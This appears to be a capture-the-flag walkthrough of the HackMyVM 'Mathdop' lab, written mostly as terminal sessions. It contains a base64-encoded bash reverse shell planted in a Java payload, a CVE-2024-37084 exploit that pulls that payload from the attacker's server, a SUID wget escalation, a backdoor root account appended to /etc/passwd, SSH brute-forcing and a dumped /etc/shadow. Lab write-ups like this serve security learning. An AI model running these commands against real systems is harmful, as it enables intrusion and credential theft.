---
date: 2025-04-25T17:41:39+08:00
title : 'HackMyVM-Mathdop'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
[5:46:30] dingtom@192.168.31.187:~ $ nmap -sVC -O 192.168.31.70 -p 22,7577,9393 -oN nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-04-25 05:46 EDT
Nmap scan report for mathdop (192.168.31.70)
Host is up (0.0015s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey:
|   2048 ac:78:16:74:49:a1:68:9d:54:84:8a:59:e9:38:10:bc (RSA)
|   256 06:0c:4d:9d:2c:32:43:d2:3d:f7:4f:82:c8:15:85:60 (ECDSA)
|_  256 3b:cd:fc:1f:dd:48:0f:ee:17:78:9a:f1:09:cb:8c:ec (ED25519)
7577/tcp open  http    Apache Tomcat (language: en)
| http-methods:
|_  Potentially risky methods: PUT PATCH DELETE
| http-title: Site doesn't have a title (application/hal+json).
|_Requested resource was http://mathdop:7577/api
9393/tcp open  http    Apache Tomcat (language: en)
|_http-title: Site doesn't have a title (application/hal+json).
| http-methods:
|_  Potentially risky methods: PUT PATCH DELETE
MAC Address: 08:00:27:38:13:75 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 3.X|4.X
OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
OS details: Linux 3.2 - 4.14
Network Distance: 1 hop

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 19.46 seconds
```

![截图 1](assets/001.png)

尝试一下

```text
[5:17:25] dingtom@192.168.31.187:~/workspace $ git clone git@github.com:Ly4j/CVE-2024-37084-Exp.git
```

![截图 2](assets/002.png)

成功

![截图 3](assets/003.png)

需要进行一下编码

```text
[6:02:25] dingtom@192.168.31.187:~ $ echo -n 'bash -c "bash -i >& /dev/tcp/192.168.31.187/1234 0>&1"' | base64
YmFzaCAtYyAiYmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjMxLjE4Ny8xMjM0IDA+JjEi

[6:04:14] dingtom@192.168.31.187:CVE-2024-37084-Exp/yaml-payload-master/src/artsploit git:(main*) $ head -n 15 AwesomeScriptEngineFactory.java
package artsploit;

import javax.script.ScriptEngine;
import javax.script.ScriptEngineFactory;
import java.io.IOException;
import java.util.List;

public class AwesomeScriptEngineFactory implements ScriptEngineFactory {

    public AwesomeScriptEngineFactory() {
        try {
            //If you want to rebound the shell: Base64 encoding is required.: bash -i >& /dev/tcp/192.168.67.147/4444  0>&1
            //then Runtime.getRuntime().exec("bash -c {echo,Base64 encoding}|{base64,-d}|{bash,-i}")
            Runtime.getRuntime().exec("bash -c {echo,YmFzaCAtYyAiYmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjMxLjE4Ny8xMjM0IDA+JjEi}|{base64,-d}|{bash,-i}");
        } catch (IOException e) {

[6:03:36] dingtom@192.168.31.187:CVE-2024-37084-Exp/yaml-payload-master git:(main*) $ python generate-yaml-payload.jar.py
adding: META-INF/ (in=0) (out=0) (stored 0%)
adding: META-INF/MANIFEST.MF (in=56) (out=56) (stored 0%)
adding: ./ (in=0) (out=0) (stored 0%)
adding: META-INF/ (in=0) (out=0) (stored 0%)
adding: META-INF/services/ (in=0) (out=0) (stored 0%)
adding: META-INF/services/javax.script.ScriptEngineFactory (in=36) (out=38) (deflated -5%)
adding: artsploit/ (in=0) (out=0) (stored 0%)
adding: artsploit/AwesomeScriptEngineFactory.class (in=1702) (out=748) (deflated 56%)
adding: artsploit/AwesomeScriptEngineFactory.java (in=1794) (out=565) (deflated 68%)
Total:
------
(in = 3572) (out = 2499) (deflated 30%)

[6:04:39] dingtom@192.168.31.187:CVE-2024-37084-Exp/yaml-payload-master git:(main*) $ ls
generate-yaml-payload.jar.py  src  yaml-payload.jar

[6:05:28] dingtom@192.168.31.187:CVE-2024-37084-Exp git:(main*) $ python cve-2024-37084-exp.py -u http://192.168.31.70:7577 -payload http://192.168.31.187/yaml-payload.jar
[1]create'CVE-2024-37084-1.0.0\package.yaml' file, payload_url: http://192.168.31.187/yaml-payload.jar
[2]The folder 'CVE-2024-37084-1.0.0' Zipped to 'CVE-2024-37084-1.0.0.zip'.
[3] Uploading malicious package...
[*]Response code：500，Suspected command executed successfully.

[6:05:56] dingtom@192.168.31.187:~/workspace $ python -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
192.168.31.70 - - [25/Apr/2025 06:06:01] "GET /yaml-payload.jar HTTP/1.1" 200 -
192.168.31.70 - - [25/Apr/2025 06:06:01] "GET /yaml-payload.jar HTTP/1.1" 200 -

(remote) cnb@921567b128b2:/workspace$ id
uid=1000(cnb) gid=1000(cnb) groups=1000(cnb)

(remote) cnb@921567b128b2:/home/cnb$ cat note
Hi mathlake
Long time no see, 256 is my favorite number. I know you are very interested in mathematics, but I have been struggling with a math problem recently. The method used is time series decomposition. I have sent you the data, and you can provide me with the mathematical expressions for T, S, and C (rounded to the nearest integer) corresponding to the month.
June 2025
```

![截图 4](assets/004.png)

```text
(remote) cnb@921567b128b2:/home/cnb$ find / -perm -4000 -type f 2>/dev/null
/bin/mount
/bin/su
/bin/umount
/usr/bin/chfn
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/newgrp
/usr/bin/passwd
/usr/local/bin/wget

(remote) cnb@921567b128b2:/home/cnb$ TF=$(mktemp)
(remote) cnb@921567b128b2:/home/cnb$ chmod +x $TF
(remote) cnb@921567b128b2:/home/cnb$ echo -e '#!/bin/sh -p\n/bin/sh -p 1>&0' >$TF
(remote) cnb@921567b128b2:/home/cnb$ /usr/local/bin/wget --use-askpass=$TF 0
\[\](remote)\[\] \[\]root@921567b128b2\[\]:\[\]/workspace\[\]$ echo 'hacker:$1$DhMw2ANK$s0Iu1RQPCyn8jbR7asAjl0:0:0:hack,,,:/root:/bin/bash' >> /etc/passwd

root@921567b128b2:~# cat /etc/hosts
127.0.0.1       localhost
::1     localhost ip6-localhost ip6-loopback
fe00::0 ip6-localnet
ff00::0 ip6-mcastprefix
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
172.17.0.3      921567b128b2

(local) pwncat$ upload vuln_helper/fscan/fscan

(remote) root@921567b128b2:/root# ./fscan -h 172.12.0.1/24

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.4
start infoscan
(icmp) Target 172.12.0.65     is alive
(icmp) Target 172.12.0.15     is alive
(icmp) Target 172.12.0.10     is alive
(icmp) Target 172.12.0.35     is alive
(icmp) Target 172.12.0.89     is alive
(icmp) Target 172.12.0.79     is alive
(icmp) Target 172.12.0.94     is alive
(icmp) Target 172.12.0.107    is alive
(icmp) Target 172.12.0.134    is alive
(icmp) Target 172.12.0.153    is alive
(icmp) Target 172.12.0.168    is alive
(icmp) Target 172.12.0.171    is alive
(icmp) Target 172.12.0.210    is alive
(icmp) Target 172.12.0.205    is alive
(icmp) Target 172.12.0.248    is alive
(icmp) Target 172.12.0.214    is alive
(icmp) Target 172.12.0.224    is alive
(icmp) Target 172.12.0.244    is alive
(icmp) Target 172.12.0.7      is alive
[*] Icmp alive hosts len is: 19
172.12.0.7:443 open
172.12.0.7:80 open
172.12.0.7:8080 open
172.12.0.7:7000 open
172.12.0.7:8081 open
172.12.0.7:8088 open
[*] alive ports len is: 6
start vulscan
[*] WebTitle https://172.12.0.7        code:404 len:0      title:None
[*] WebTitle http://172.12.0.7:8088    code:401 len:0      title:None

(local) pwncat$ download data.xlsx
data.xlsx ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100.0% • 10.3/10.3 KB • ? • 0:00:00[06:31:07] downloaded 10.30KiB in 0.03 seconds                                                                                                  download.py:71
(local) pwncat$ download test.png
test.png ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100.0% • 3.9/3.9 KB • ? • 0:00:00[06:31:12] downloaded 3.91KiB in 0.02 seconds                                                                                                   download.py:71
(local) pwncat$ download true.png
true.png ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100.0% • 8.8/8.8 KB • ? • 0:00:00[06:31:18] downloaded 8.81KiB in 0.07 seconds
```

![截图 5](assets/005.png)

![截图 6](assets/006.png)

```text
54 2 0
```

这个数值并不是很准确，我们直接进行爆破吧

```text
[11:24:38] dingtom@192.168.31.187:~/workspace $ cat wordlist.sh
for T in $(seq 50 60)
do
        for S in $(seq 0 4)
        do
                for C in $(seq 0 4)
                do
                        echo -n "$T*$S*$C" | sha256sum | awk '{print $1}' >> wordlist.txt
                        echo "$T*$S*$C" | sha256sum | awk '{print $1}' >> wordlist.txt
                done
        done
done

[11:26:07] dingtom@192.168.31.187:~/workspace $ hydra -l mathlake -P wordlist.txt ssh://192.168.31.165 -I
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2025-04-25 11:26:11
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[WARNING] Restorefile (ignored ...) from a previous session found, to prevent overwriting, ./hydra.restore
[DATA] max 16 tasks per 1 server, overall 16 tasks, 550 login tries (l:1/p:550), ~35 tries per task
[DATA] attacking ssh://192.168.31.165:22/
[STATUS] 267.00 tries/min, 267 tries in 00:01h, 287 to do in 00:02h, 12 active
[22][ssh] host: 192.168.31.165   login: mathlake   password: 9bd29d2c90998b5af05b3fdf10d9ab4c9eff53f2a827fbc39247200874ab6ca3
1 of 1 target successfully completed, 1 valid password found
[WARNING] Writing restore file because 4 final worker threads did not complete until end.
[ERROR] 4 targets did not resolve or could not be connected
[ERROR] 0 target did not complete
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2025-04-25 11:27:23

(remote) mathlake@mathdop:/home/mathlake$ id
uid=1000(mathlake) gid=1000(mathlake) groups=1000(mathlake) context=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023
(remote) mathlake@mathdop:/home/mathlake$ cat user.txt
flag{d79b3daf297f1ad136284d93900c0fe8543a52eb}

(remote) mathlake@mathdop:/home/mathlake$ sudo -l
Matching Defaults entries for mathlake on mathdop:
    !visiblepw, always_set_home, match_group_by_gid, always_query_group_plugin, env_reset, env_keep="COLORS DISPLAY HOSTNAME HISTSIZE KDEDIR LS_COLORS",
    env_keep+="MAIL PS1 PS2 QTDIR USERNAME LANG LC_ADDRESS LC_CTYPE", env_keep+="LC_COLLATE LC_IDENTIFICATION LC_MEASUREMENT LC_MESSAGES",
    env_keep+="LC_MONETARY LC_NAME LC_NUMERIC LC_PAPER LC_TELEPHONE", env_keep+="LC_TIME LC_ALL LANGUAGE LINGUAS _XKB_CHARSET XAUTHORITY",
    secure_path=/sbin\:/bin\:/usr/sbin\:/usr/bin

User mathlake may run the following commands on mathdop:
    (ALL) NOPASSWD: /opt/secure_input_handler.sh
(remote) mathlake@mathdop:/home/mathlake$ cat /opt/secure_input_handler.sh
#!/bin/bash
export PATH="/usr/bin"

read -p "Input Command: " user_input

decoded_input=$(echo -n "$user_input" | base64 -d 2>/dev/null | tr -d '\r\0\a' | col -b)
if [[ ${#user_input} -gt 128 || -z "$decoded_input" ]]; then
    echo "[!] Decoding failed or input is too long" >&2
    exit 2
fi

filtered_input=$(echo "$decoded_input" | tr -cd 'a-zA-Z0-9\-_/ :.' | sed -e 's/[[:space:]]\+/ /g' -e 's/^[ \t]*//' -e 's/[ \t]*$//')

IFS=' ' read -ra cmd_args <<< "$filtered_input"
command="${cmd_args[0]}"
command_clean=$(echo "$command" | tr -d -c 'a-zA-Z0-9')

allowed_commands=("date" "pwd" "echo")
if ! printf "%s\n" "${allowed_commands[@]}" | grep -qxF "$command_clean"; then
    echo "[!] Illegal instruction: $command_clean" >&2
    exit 3
fi

/usr/bin/timeout 2 /usr/bin/bash -c "${filtered_input}"
```

这个地方设计 date 的任意文件读取，我正好知道

![截图 7](assets/007.png)

```text
(remote) mathlake@mathdop:/home/mathlake$ cat exp.sh
#!/bin/bash
input=$(echo -n "date -f $1"|base64)
echo -n $input

(remote) mathlake@mathdop:/home/mathlake$ bash exp.sh /etc/passwd
ZGF0ZSAtZiAvZXRjL3Bhc3N3ZA==
```

这个地方理论是个爆破 root.txt，但是看到 shadow 里面有奇怪的注释

```text
(remote) mathlake@mathdop:/home/mathlake$ bash exp.sh /etc/shadow | sudo /opt/secure_input_handler.sh
date: invalid date ‘# Worth waiting for’
date: invalid date ‘# 9e9feaf74138c66fbaadba5a9da259c5’
date: invalid date ‘root:$6$WUx.0Qf6$/oYqJocLrdpGZJup8oAxMoxjJnZ3huUNKno6TObA/fcbax0yhptGiAP2pNcjJfsCQ0o5H2RgpyP6R/CiZh33m.:20177:0:99999:7:::’
date: invalid date ‘bin:*:18353:0:99999:7:::’
date: invalid date ‘daemon:*:18353:0:99999:7:::’
date: invalid date ‘adm:*:18353:0:99999:7:::’
date: invalid date ‘lp:*:18353:0:99999:7:::’
date: invalid date ‘sync:*:18353:0:99999:7:::’
date: invalid date ‘shutdown:*:18353:0:99999:7:::’
date: invalid date ‘halt:*:18353:0:99999:7:::’
date: invalid date ‘mail:*:18353:0:99999:7:::’
date: invalid date ‘operator:*:18353:0:99999:7:::’
date: invalid date ‘games:*:18353:0:99999:7:::’
date: invalid date ‘ftp:*:18353:0:99999:7:::’
date: invalid date ‘nobody:*:18353:0:99999:7:::’
date: invalid date ‘systemd-network:!!:20157::::::’
date: invalid date ‘dbus:!!:20157::::::’
date: invalid date ‘polkitd:!!:20157::::::’
date: invalid date ‘sshd:!!:20157::::::’
date: invalid date ‘postfix:!!:20157::::::’
date: invalid date ‘mathlake:$6$XdfsxCCu$sHnJOhJpbvkbW/aLnCE/4QyYVYW0j2DNSByRxiJ2pLuFJkXi8Yk.wD33.SEUxtTuZ3z1xYqchgilvmX2yzZsq.:20177:0:99999:7:::’

(remote) mathlake@mathdop:/home/mathlake$ su
Password:Worth waiting for

(remote) root@mathdop:/root# cat r00000000000000000000000000000000000000000000000000000t.txt
flag{29975f78aafc266eaa88520357552917d1164964}
```
